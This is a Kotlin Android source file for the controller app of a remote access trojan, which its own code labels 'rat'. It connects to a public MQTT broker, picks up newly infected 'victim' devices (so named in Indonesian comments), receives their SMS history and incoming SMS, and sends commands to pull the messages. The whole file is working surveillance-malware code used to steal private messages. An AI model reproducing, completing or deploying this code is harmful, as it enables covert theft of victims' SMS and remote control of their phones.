package com.example.controller

import android.os.Bundle
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.cardview.widget.CardView
import org.eclipse.paho.client.mqttv3.*
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence

class MainActivity : AppCompatActivity() {
    private lateinit var mqttClient: MqttClient
    private lateinit var tvLog: TextView
    private lateinit var tvTargetDevice: TextView
    private var targetDevice = "" // ID device korban otomatis diisi
    private val broker = "tcp://broker.hivemq.com:1883"

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        tvLog = findViewById(R.id.tv_log)
        tvTargetDevice = findViewById(R.id.tv_target_device)

        try {
            mqttClient = MqttClient(broker, "controller_${System.currentTimeMillis()}", MemoryPersistence())
            val options = MqttConnectOptions().apply { isAutomaticReconnect = true }
            mqttClient.connect(options)

            // LISTENER OTOMATIS: Nangkep ID device baru
            mqttClient.subscribe("rat/online") { _, msg ->
                val newDevice = String(msg.payload)
                if (targetDevice.isEmpty() || targetDevice != newDevice) {
                    targetDevice = newDevice
                    runOnUiThread {
                        tvTargetDevice.text = "Target Device: $targetDevice"
                        tvLog.append("\n[+] Device terdeteksi: $targetDevice")
                        
                        // Subscribe ke data device ini
                        try {
                            mqttClient.subscribe("rat/smshistory/$targetDevice") { _, m ->
                                runOnUiThread { tvLog.append("\n[SMS] ${String(m.payload)}") }
                            }
                            mqttClient.subscribe("rat/sms/$targetDevice") { _, m ->
                                runOnUiThread { tvLog.append("\n[NEW SMS] ${String(m.payload)}") }
                            }
                        } catch (e: Exception) {}
                    }
                }
            }
        } catch (e: Exception) {
            tvLog.text = "Gagal konek: ${e.message}"
        }

        findViewById<CardView>(R.id.card_sms).setOnClickListener {
            if (targetDevice.isNotEmpty()) {
                try {
                    mqttClient.publish("rat/command/$targetDevice", MqttMessage("get_sms".toByteArray()))
                    tvLog.append("\n> Menarik SMS dari $targetDevice...")
                } catch (e: Exception) {
                    tvLog.append("\n> Gagal kirim perintah")
                }
            } else {
                tvLog.append("\n> Belum ada device terdeteksi")
            }
        }

        findViewById<CardView>(R.id.card_lock).setOnClickListener {
            tvLog.append("\n> Fitur lock belum diimplementasi di versi MQTT")
        }
    }
}
